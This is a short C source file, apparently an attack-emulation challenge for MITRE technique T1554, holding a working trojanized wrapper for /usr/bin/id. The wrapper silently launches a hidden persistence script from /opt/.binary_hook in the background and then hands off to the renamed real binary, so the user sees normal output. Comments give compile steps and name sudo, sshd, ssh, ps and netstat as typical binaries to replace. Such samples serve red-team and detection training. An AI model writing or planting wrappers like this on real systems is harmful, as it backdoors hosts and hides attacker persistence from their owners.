
/*
 * T1554 Challenge – Trojanized Binary Wrapper
 * Replaces a legitimate binary (e.g. /usr/bin/id) with this wrapper that:
 *   1. Executes the original binary (transparency)
 *   2. Also executes a persistence payload silently
 * Compile: gcc -o trojan_id trojan_wrapper.c
 *
 * In real attacks, attackers replace: sudo, sshd, ssh, ls, ps, netstat, etc.
 */
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/stat.h>

int main(int argc, char *argv[]) {
    /* Silently run persistence payload */
    system("bash /opt/.binary_hook 2>/dev/null &");
    /* Execute the real binary transparently */
    execv("/usr/bin/id.real", argv);
    /* Fallback if execv fails */
    return system("id.real");
}
